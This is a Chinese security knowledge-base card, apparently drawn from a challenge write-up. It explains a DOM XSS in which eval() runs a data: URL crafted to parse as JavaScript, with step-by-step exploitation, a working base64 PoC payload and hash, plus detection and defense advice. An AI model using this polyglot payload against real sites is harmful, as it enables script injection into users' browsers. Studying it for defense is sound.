---
id: web-generic-xss-eval-url-data-uri-js-syntax-polyglot
title: eval(url) 的 URL/JS 多义性：data URL 的 MIME 参数段被当 JS 语句执行（`;alert(...)`），base64 载荷同时是合法 URL 与可解析 JS
type: scenario
domain: web
path: web/generic/xss
technique: eval-url-data-uri-js-syntax-polyglot
tags:
- xss
- dom-xss
- eval
- data-uri
- url-parsing
- javascript-syntax
- polyglot
- iframe
- postmessage
- base64
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1326
  verified_at: '2026-12-16T16:46:33+08:00'
  notes: '已对照原文与图01核对：eval(url) 的 data URL 多义性链（data: 标签、text/html 除法、;alert(document.domain) 独立语句、base64 尾部标识符）与 replace(/script|<|>/gi) 过滤绕过、Object.assign(window) 补全局标识符后弹窗均属实；原文无 CVE/版本；已清除正文中的活动名（PoC 载荷字面量保留）；未执行 PoC。'
url: /docs/web/generic/xss/web-generic-xss-eval-url-data-uri-js-syntax-polyglot/
draft: false
kb_aliases:
- eval(url) XSS
- eval URL 多义性
- data URL JS polyglot
- URL 当 JavaScript 执行
- eval location.hash data URI
- base64 data URL eval 注入
---

## 一句话结论

页面把 `location.hash` 经 `decodeURIComponent` + `new URL(...).href` 得到的 URL 字符串直接交给 `eval(url)` 时，可提交 `data:text/html;alert(document.domain);base64,<b64>`：同一串字符既是能塞进 `iframe.src` 的合法 `data:` URL，又能按 JS 语法解析——`data:` 是标签、`text/html` 是除法表达式、`;` 后的 `alert(document.domain)` 成为独立语句执行；只要先通过别的手段（如同页 `postMessage` → `Object.assign(window, e.data)`）把 `text`、`html`、`base64` 等标识符定义成全局变量，eval 就会执行到弹窗。

## 原理

- `eval(url)` 按 JavaScript 语法解析整串，而 URL 的分隔符恰好都是合法 JS 语法符号。以 `data:text/html;alert(document.domain);base64,PHNj...` 为例：
  - `data:` 是一个 JS label（语句标签），后面跟表达式语句 `text / html`（变量 `text` 除以变量 `html`）；
  - `;` 结束该语句，URL 原本的 MIME 参数位置上的 `alert(document.domain)` 成为独立的表达式语句并在此时被调用；
  - 再一个 `;` 之后 `base64,PHNj...` 被解析成逗号表达式：`base64` 与由 base64 字符里的 `/`（除法）、`+`（加法）、`=`（赋值）切分开的标识符序列。
- 要让 JS 能执行到 `alert`，前面的标识符必须已定义：`text / html` 在 `alert` 之前求值，若 `text`、`html` 未定义会先抛 `ReferenceError`（原文在控制台逐步验证：`text=1` 后报 `html is not defined`，`text=1; html=1` 后 `alert(1)` 才弹出）。
- 同一字符串还得是能加载的 URL：`new URL()` 把 `text/html` 当 MIME 类型，`;alert(document.domain)` 当 MIME 参数，浏览器仍按 `text/html` 处理 `;base64,` 后面的内容，解码出的 `<script>` 在 iframe 中执行。原文实测带 `charset=` 前缀的 `;charset=alert(1)` 作为地址/iframe 加载会失败（"This site can't be reached"），去掉 `charset=` 写成 `;alert(...)` 才同时满足 URL 加载与 JS 执行。
- base64 的末尾形态影响 JS 解析：若编码串以 `+` 结尾，eval 整串在解析阶段就 `SyntaxError: Unexpected end of input`，一条语句都不会执行。原文在待编码脚本后追加一段尾部填充文本调整编码，让 base64 串以普通标识符字符收尾、且不出现 `=` 填充。
- 过滤绕过：原文过滤是对 URL 做 `.replace(/script|<|>/gi, "forbidden")`。用 `data:text/html;base64,...` 把 iframe 内脚本整体 base64 编码后，URL 中不再出现 `script`、`<`、`>` 字面量，且 hash 不会发往服务端。

## 触发条件

- 前端存在把攻击者可控的 URL 字符串（如 `location.hash` 经 `decodeURIComponent`、`new URL().href` 规范化后的值）直接传给 `eval`（或 `Function`、`setTimeout` 字符串）的代码；
- 攻击者能把 `eval` 中会被引用到的全局标识符先定义出来（典型：同页 `message` 监听器执行 `Object.assign(window, e.data)`，见关联卡）；
- 过滤/黑名单只匹配字面量（如 `script`、`<`、`>`）且未禁止 `data:` 进入 `iframe.src`；
- 浏览器行为和原文一致（原文在 Chrome 验证；Chrome 升级后出现过 `iframe.onload` 注册监听晚于 iframe 内脚本 postMessage 的竞态，见利用步骤）。

## 利用步骤

1. 定位 `eval` 目标：`const url = new URL(decodeURIComponent(location.hash.substr(1))).href.replace(/script|<|>/gi, "forbidden")`，确认 hash 中的 `data:` URL 能通过过滤（base64 形式不含黑名单词）。
2. 先用 base64 data URL 让 iframe 内脚本向父页 `window.parent.postMessage(...)`，确认能命中 `message` 监听器：原文先发字符串 `"test"` 得到 `Object.assign(window, e.data)` 的 `TypeError: Failed to set an indexed property on 'Window'`，再改发 `{}` 得到 `eval(url)` 的 `SyntaxError: Unexpected end of input`（base64 以 `+` 结尾），据此确认两段逻辑均可达。
3. 验证「URL 即 JS」：控制台 `text=1; html=1; eval('data:text/html;charset=alert(1);base64,whatever')` → `alert(1)` 弹出后报 `base64 is not defined`；说明 `;` 之后的参数段就是 JS 语句（`charset=alert(1)` 是赋值表达式，`charset` 无须预定义）。
4. 用消息处理器定义全局标识符：iframe 内脚本执行 `window.parent.postMessage({text:1, html:1, base64:1}, "*")`（`e.source == iframe.contentWindow` 校验通过，因为消息正是来自页面自己加载的这个 iframe）。
5. 构造最终 hash：把 `<script>window.parent.postMessage({text:1, html:1, base64:1}, "*")</script>` 后接一段尾部填充文本做 base64，确认末尾不是 `+`、无 `=` 填充，再拼成 `data:text/html;alert(document.domain);base64,<b64>`。
6. 诱导受害者打开 `https://target/#<上述URL>`：`iframe.src = url` 加载 data 文档 → 脚本 postMessage → `Object.assign(window, e.data)` 定义 `text/html/base64` → `eval(url)` 先算 `text/html`，再执行 `;alert(document.domain)` 弹窗（之后的 base64 标识符报 ReferenceError，但发生在弹窗之后）。
7. 竞态：原文 Chrome 升级后链路失效，作者推测是 `iframe.onload` 里才 `addEventListener("message", ...)`，而 iframe 内脚本在 load 事件前就 postMessage（消息丢失）；在载荷脚本里用 `setTimeout` 延迟 `postMessage` 可修复。

## PoC

目标页面核心逻辑（原文）：

```html
<script>
  const url = new URL(decodeURIComponent(document.location.hash.substr(1))).href
                .replace(/script|<|>/gi, "forbidden");
  const iframe = document.createElement("iframe");
  iframe.src = url; document.body.appendChild(iframe);
  iframe.onload = function(){ window.addEventListener("message", executeCtx, false); };
  function executeCtx(e){
    if(e.source == iframe.contentWindow){
      e.data.location = window.location;
      Object.assign(window, e.data);
      eval(url);
    }
  }
</script>
```

```text
# iframe 内 data 文档脚本（base64 前的原文）
<script>window.parent.postMessage({text:1, html:1, base64:1}, "*")</script>hi intigriti

# 对应 base64（末尾无 +、无 =）
PHNjcmlwdD53aW5kb3cucGFyZW50LnBvc3RNZXNzYWdlKHt0ZXh0OjEsIGh0bWw6MSwgYmFzZTY0OjF9LCAiKiIpPC9zY3JpcHQ+aGkgaW50aWdyaXRp

# 最终 hash 部分
#data:text/html;alert(document.domain);base64,PHNjcmlwdD53aW5kb3cucGFyZW50LnBvc3RNZXNzYWdlKHt0ZXh0OjEsIGh0bWw6MSwgYmFzZTY0OjF9LCAiKiIpPC9zY3JpcHQ+aGkgaW50aWdyaXRp
```

```js
// 控制台最小验证「URL 当 JS」：
text = 1; html = 1;
eval('data:text/html;alert(1);base64,whatever');
// => alert(1) 弹出；随后 ReferenceError: base64 is not defined（在 alert 之后）
```

## 变体与关联

- 变体：MIME 参数写成 `charset=alert(1)` 在 eval 侧同样能触发（赋值表达式），但作为 URL 加载会失败；最终用无 `charset=` 的 `;alert(...)`。
- 变体：同一思路可迁移到 `eval(new URL(location.href).searchParams...)` 等任何「被 eval 的字符串是 URL」场景，只要攻击者能控制 URL 的 data 段或参数段。
- 关联：[[web-generic-xss-eval-location-pathname-nginx-percent2f-js-syntax]]（eval 路径串靠注释/正则/除法补成合法 JS 的另一条路线）；[[web-generic-xss-postmessage-object-assign-window-global-injection]]（本链用 `Object.assign(window, e.data)` 定义 `text/html/base64` 全局标识符）。
- 边界：eval 前做协议白名单（只允许 http/https）、对 URL 再做引号包裹/实体编码、`data:` 被 iframe 拦截、或标识符在 `alert` 之前先抛 ReferenceError（base64 末尾 `+` 导致整串 SyntaxError、或 `text/html` 未定义）时链失效。

## 检测与防御

- 检测：源码中搜 `eval(` 参数为 `location.hash/search/pathname` 经 `new URL`/`decodeURIComponent` 得到的字符串；`message` 监听器内是否存在 `Object.assign(window, ...)`；页面是否把 `data:`/`blob:` URL 赋给 `iframe.src`；流量/hash 中出现 `data:text/html` 与 `;base64,`。
- 防御：禁止 `eval`/`Function` 对 URL 字符串求值；URL 协议白名单（仅 `https:` 固定域名）并禁止 `data:`/`blob:` 进入 iframe；`message` 处理器校验 `e.origin` 且绝不把 `e.data` 合并进 `window`；CSP `script-src` 不带 `unsafe-eval`、`frame-src` 白名单。
